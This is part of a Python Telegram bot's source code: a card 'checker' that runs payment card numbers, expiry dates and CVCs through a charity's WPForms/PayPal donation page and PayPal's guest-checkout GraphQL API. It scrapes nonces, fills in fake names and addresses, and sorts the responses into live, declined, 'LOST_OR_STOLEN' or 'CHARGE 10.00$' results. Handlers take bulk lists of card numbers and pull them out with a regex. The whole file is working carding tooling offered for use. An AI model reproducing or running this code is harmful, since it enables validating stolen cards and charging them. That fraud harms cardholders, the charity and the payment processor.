            card_country = _gstr_safe(txt, '"alpha2":"', '"').upper() or _gstr_safe(txt, '"country":"', '"').upper() or "US"
            addr_bundle = _address_for_country(card_country, firstname, lastname)

            brand_map = {"MASTERCARD": "MASTER_CARD", "AMERICAN EXPRESS": "AMEX"}
            brands = brand_map.get(brands, brands)

            headers = {
                'Host': 'lounsburyhouse.org', 'Cache-Control': 'max-age=0', 'User-Agent': useragents,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                'Sec-Fetch-Site': 'none', 'Sec-Fetch-Mode': 'navigate', 'Sec-Fetch-Dest': 'document',
                'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7', 'Priority': 'u=0, i',
            }
            response = sr.get('https://lounsburyhouse.org/donate/', headers=headers, timeout=15)
            resp = response.text
            nonceSub = _gstr_safe(resp, '"create_subscription":"', '"')

            headers = {
                'Host': 'lounsburyhouse.org', 'User-Agent': useragents, 'Accept': '*/*',
                'Origin': 'https://lounsburyhouse.org', 'Sec-Fetch-Site': 'same-origin',
                'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty',
                'Referer': 'https://lounsburyhouse.org/donate/',
                'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7', 'Priority': 'u=1, i',
            }
            params = {'action': 'wpforms_paypal_commerce_create_subscription'}
            payload = {
                'wpforms[fields][4]': (None, ''), 'wpforms[fields][6]': (None, ''),
                'wpforms[fields][1][first]': (None, 'Martin'), 'wpforms[fields][1][last]': (None, 'Mark'),
                'wpforms[fields][3]': (None, email), 'wpforms[fields][2]': (None, '10.00'),
                'wpforms[fields][5]': (None, ''), 'wpforms[fields][11][orderID]': (None, ''),
                'wpforms[fields][11][subscriptionID]': (None, ''), 'wpforms[fields][11][source]': (None, ''),
                'wpforms[fields][11][cardname]': (None, ''), 'wpforms[recaptcha]': (None, ''),
                'wpforms[id]': (None, '464'), 'page_title': (None, 'DONATE'),
                'page_url': (None, 'https://lounsburyhouse.org/donate/'), 'url_referer': (None, ''),
                'page_id': (None, '332'), 'wpforms[post_id]': (None, '332'),
                'total': (None, '10'), 'planId': (None, ''), 'nonce': (None, nonceSub),
            }
            response = sr.post('https://lounsburyhouse.org/wp-admin/admin-ajax.php', params=params, headers=headers, files=payload, timeout=15)
            resp = response.text
            idTokenCart = _gstr_safe(resp, '"id":"', '"')

            headers = {
                'Host': 'www.paypal.com', 'User-Agent': useragents, 'Accept': 'application/json',
                'X-Requested-By': 'smart-payment-buttons', 'Origin': 'https://www.paypal.com',
                'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty',
                'Sec-Fetch-Storage-Access': 'active', 'Referer': 'https://www.paypal.com/',
                'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7', 'Priority': 'u=1, i',
            }
            response = sr.post(f'https://www.paypal.com/smart/api/billagmt/subscriptions/{idTokenCart}/cartid', headers=headers, timeout=15)
            TokenCheckout = _gstr_safe(response.text, '"token":"', '"')

            headers = {
                'Host': 'www.paypal.com', 'Accept': '*/*', 'Content-Type': 'application/json',
                'X-Locale': 'en_US', 'Paypal-Client-Context': TokenCheckout,
                'X-App-Name': 'checkoutuinodeweb_weasley',
                'Paypal-Client-Metadata-Id': 'uid_4b05a89a5f_mtu6mze6mzg',
                'User-Agent': useragents, 'X-Country': addr_bundle["country"],
                'Origin': 'https://www.paypal.com', 'Sec-Fetch-Site': 'same-origin',
                'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty',
                'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7', 'Priority': 'u=1, i',
            }
            json_data = {
                'operationName': 'OnboardGuestMutation',
                'variables': {
                    'card': {'cardNumber': n, 'expirationDate': f'{mm}/20{yy}', 'securityCode': cvc, 'type': brands},
                    'country': addr_bundle["country"], 'email': email,
                    'firstName': firstname, 'lastName': lastname,
                    'phone': addr_bundle["phone"], 'supportedThreeDsExperiences': ['IFRAME'],
                    'token': TokenCheckout, 'billingAddress': addr_bundle["billingAddress"],
                    'shippingAddress': addr_bundle["shippingAddress"], 'crsData': None,
                },
                'query': 'mutation OnboardGuestMutation($bank: BankAccountInput, $billingAddress: AddressInput, $card: CardInput, $country: CountryCodes, $currencyConversionType: CheckoutCurrencyConversionType, $dateOfBirth: DateOfBirth, $email: String, $firstName: String!, $lastName: String!, $phone: PhoneInput, $shareAddressWithDonatee: Boolean, $shippingAddress: AddressInput, $supportedThreeDsExperiences: [ThreeDSPaymentExperience], $token: String!) {\n  onboardAccount: onboardGuest(\n    bank: $bank\n    billingAddress: $billingAddress\n    card: $card\n    country: $country\n    currencyConversionType: $currencyConversionType\n    dateOfBirth: $dateOfBirth\n    email: $email\n    firstName: $firstName\n    lastName: $lastName\n    phone: $phone\n    shareAddressWithDonatee: $shareAddressWithDonatee\n    shippingAddress: $shippingAddress\n    token: $token\n  ) {\n    buyer {\n      auth {\n        accessToken\n        __typename\n      }\n      userId\n      __typename\n    }\n    flags {\n      is3DSecureRequired\n      __typename\n    }\n    ...fundingOptions\n    paymentContingencies {\n      threeDomainSecure(experiences: $supportedThreeDsExperiences) {\n        status\n        redirectUrl {\n          href\n          __typename\n        }\n        method\n        parameter\n        experience\n        requestParams {\n          key\n          value\n          __typename\n        }\n        __typename\n      }\n      ...threeDSContingencyData\n      __typename\n    }\n    __typename\n  }\n}\n\nfragment fundingOptions on CheckoutSession {\n  fundingOptions {\n    allPlans {\n      fundingSources {\n        fundingInstrument {\n          id\n          __typename\n        }\n        amount {\n          currencyCode\n          currencyValue\n          __typename\n        }\n        __typename\n      }\n      fundingContingencies {\n        ... on OpenBankingContingency {\n          encryptedId\n          contingencyReasons\n          contingencyType\n          __typename\n        }\n        __typename\n      }\n      __typename\n    }\n    fundingInstrument {\n      id\n      lastDigits\n      name\n      nameDescription\n      type\n      __typename\n    }\n    __typename\n  }\n  __typename\n}\n\nfragment threeDSContingencyData on PaymentContingencies {\n  threeDSContingencyData {\n    name\n    causeName\n    resolution {\n      type\n      resolutionName\n      paymentCard {\n        billingAddress {\n          line1\n          line2\n          city\n          state\n          country\n          postalCode\n          __typename\n        }\n        expireYear\n        expireMonth\n        currencyCode\n        cardProductClass\n        id\n        encryptedNumber\n        type\n        number\n        bankIdentificationNumber\n        __typename\n      }\n      contingencyContext {\n        deviceDataCollectionUrl {\n          href\n          __typename\n        }\n        jwtSpecification {\n          jwtDuration\n          jwtIssuer\n          jwtOrgUnitId\n          type\n          __typename\n        }\n        authenticationProvider\n        cardBrandProcessed\n        reason\n        referenceId\n        source\n        __typename\n      }\n      __typename\n    }\n    __typename\n  }\n  __typename\n}\n',
            }
            response = sr.post('https://www.paypal.com/graphql?OnboardGuestMutation', headers=headers, json=json_data, timeout=15)
            resp = response.text
            gateway_response = resp
            messager = _gstr_safe(resp, '"message":"', '"')

            for low_bal_code in ["INSUFFICIENT_FUNDS", "LOW_BALANCE", "INSUFFICIENT_BALANCE", "FUNDS_NOT_AVAILABLE"]:
                if low_bal_code in resp or messager == low_bal_code:
                    return "INSUFFICIENT_FUNDS"

            for code in ["GUEST_CARD_COUNTRY_MISMATCH","CVV2_FAILURE","ISSUER_DECLINE","INVALID_SECURITY_CODE","CARD_GENERIC_ERROR","CREATE_CARD_ACCOUNT_CANDIDATE_VALIDATION_ERROR","TOKEN_UNDEFINED","RISK_DISALLOWED","DO_NOT_HONOR","ACCOUNT_CLOSED","PAYER_ACCOUNT_LOCKED_OR_CLOSED","LOST_OR_STOLEN","SUSPECTED_FRAUD","INVALID_ACCOUNT","REATTEMPT_NOT_PERMITTED","ACCOUNT_BLOCKED_BY_ISSUER","INVALID_BILLING_ADDRESS","EXISTING_ACCOUNT_RESTRICTED","OAS_VALIDATION_ERROR","OAS_GENERIC_ERROR"]:
                if code in resp or messager == code:
                    return code

            charge_markers = ["accessToken","userId","APPROVED","COMPLETED","ACTIVE","SUBSCRIPTION_APPROVED","PAYMENT_CAPTURED","CHARGED"]
            if any(marker in resp for marker in charge_markers):
                return "CHARGE 10.00$"

            return "UNCONFIRMED_RESPONSE"
        except Exception:
            if attempt == 4:
                return "NETWORK_ERROR"
            time.sleep(1)
    return "UNKNOWN_ERROR"

def pali(ccx):
    return ppl10(ccx)

# --- [ Callback Handlers ] ---
@bot.callback_query_handler(func=lambda call: True)
def handle_all_callbacks(call):
    if call.data == "check_again":
        bot.answer_callback_query(call.id, "🔄 Ready for new card!")
        msg = bot.send_message(call.message.chat.id, "<b>📝 Send Card (CC|MM|YY|CVC):</b>", parse_mode='HTML')
        bot.register_next_step_handler(msg, lambda m: threading.Thread(target=manual_check, args=(m,)).start())
    elif call.data == "stop_check":
        stop_flags[call.message.chat.id] = True
        bot.answer_callback_query(call.id, "🛑 Stopping the process...")
        bot.edit_message_text("<b>🛑 Check Stopped </b>", call.message.chat.id, call.message.message_id, parse_mode='HTML')
    else:
        bot.answer_callback_query(call.id)

def clean_my_combo(message):
    text = ""
    if message.document:
        try:
            file_info = bot.get_file(message.document.file_id)
            downloaded_file = bot.download_file(file_info.file_path)
            text = downloaded_file.decode('utf-8')
        except Exception:
            bot.reply_to(message, "❌ Failed to read file. Make sure it is a text (.txt) file.")
            return
    elif message.text:
        text = message.text
    else:
        bot.reply_to(message, "❌ Please send text or a file containing the data.")
        return
    cards = re.findall(r'\d{15,16}[\s|]\d{1,2}[\s|]\d{2,4}[\s|]\d{3,4}', text)
    if not cards:
        bot.reply_to(message, "<b>❌ No cards found in valid format (16|12|25|000).</b>", parse_mode='HTML')
        return
    clean_cards = [re.sub(r'[\s|]+', '|', card) for card in cards]
    result_text = "\n".join(clean_cards)
    count = len(clean_cards)
    if count > 30:
        file_name = f"Cleaned_{message.chat.id}.txt"
        with open(file_name, "w") as f:
            f.write(result_text)
        with open(file_name, "rb") as f:
            bot.send_document(message.chat.id, f, caption=f"<b>✅ Extracted {count} cards successfully.</b>", parse_mode='HTML')
        os.remove(file_name)
    else:
        bot.reply_to(message, f"<b>✅ Extracted {count} cards:</b>\n\n<code>{result_text}</code>", parse_mode='HTML')

# --- [ Run Bot ] ---
print(f"{BOT_NAME} Started...")
bot.infinity_polling(skip_pending=True)